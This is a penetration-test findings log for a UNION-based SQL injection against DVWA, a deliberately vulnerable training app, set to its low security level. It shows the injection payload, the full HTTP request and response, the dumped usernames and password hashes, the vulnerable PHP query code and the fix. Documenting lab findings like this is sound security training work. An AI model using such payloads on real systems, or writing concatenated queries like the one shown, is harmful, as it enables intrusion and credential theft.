# Findings Log — DVWA SQL Injection, Security: Low

## F-001 — UNION-based SQL injection dumps user password hashes
- Phase: exploitation
- Status: confirmed
- Severity: critical
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/sqli/
- Timestamp: 2026-08-18T13:27:39Z
- Description: LOW concatenates the `id` parameter directly into a quoted SQL query. Injecting `0' UNION SELECT user,password FROM users-- -` returned all usernames and password hashes.
- Evidence:
  - Command: GET `/dvwa/vulnerabilities/sqli/?id=0'%20UNION%20SELECT%20user,password%20FROM%20users--%20-&Submit=Submit&proof=sqli-low-20260818`
  - Output: `admin / 5f4dcc3b5aa765d61d8327deb882cf99`, `gordonb / 55492c49ac624a35b371116192a67c1b`, `1337 / 8d3533d75ae2c3966d7e0d4fcc69216b`, `pablo / 0d107d09f5bbe40cade3de5c71e9e9b7`, `smithy / 5f4dcc3b5aa765d61d8327deb882cf99`
  - Screenshot: ![SQLi low result](evidence/sqli-low-result.png)

HTTP Request
```http
GET /dvwa/vulnerabilities/sqli/?id=0'%20UNION%20SELECT%20user,password%20FROM%20users--%20-&Submit=Submit&proof=sqli-low-20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
Cookie: PHPSESSID=vdvnrn64ko4etllfskjk73uvto; security=low
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
...
<pre>ID: 0' UNION SELECT user,password FROM users-- -<br />First name: admin<br />Surname: 5f4dcc3b5aa765d61d8327deb882cf99</pre>
<pre>... gordonb ... 55492c49ac624a35b371116192a67c1b</pre>
<pre>... 1337 ... 8d3533d75ae2c3966d7e0d4fcc69216b</pre>
<pre>... pablo ... 0d107d09f5bbe40cade3de5c71e9e9b7</pre>
<pre>... smithy ... 5f4dcc3b5aa765d61d8327deb882cf99</pre>
```
- Impact: Full disclosure of credential material from the users table.
- Remediation: Parameterize queries and never concatenate raw input.
- Vulnerable code:
```php
$id = $_REQUEST[ 'id' ];
$query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id';";
```
- Why it is vulnerable: attacker input breaks out of the quoted predicate and appends attacker-controlled SQL.
- File/path reference: `D:\xampp\htdocs\dvwa\vulnerabilities\sqli\source\low.php`
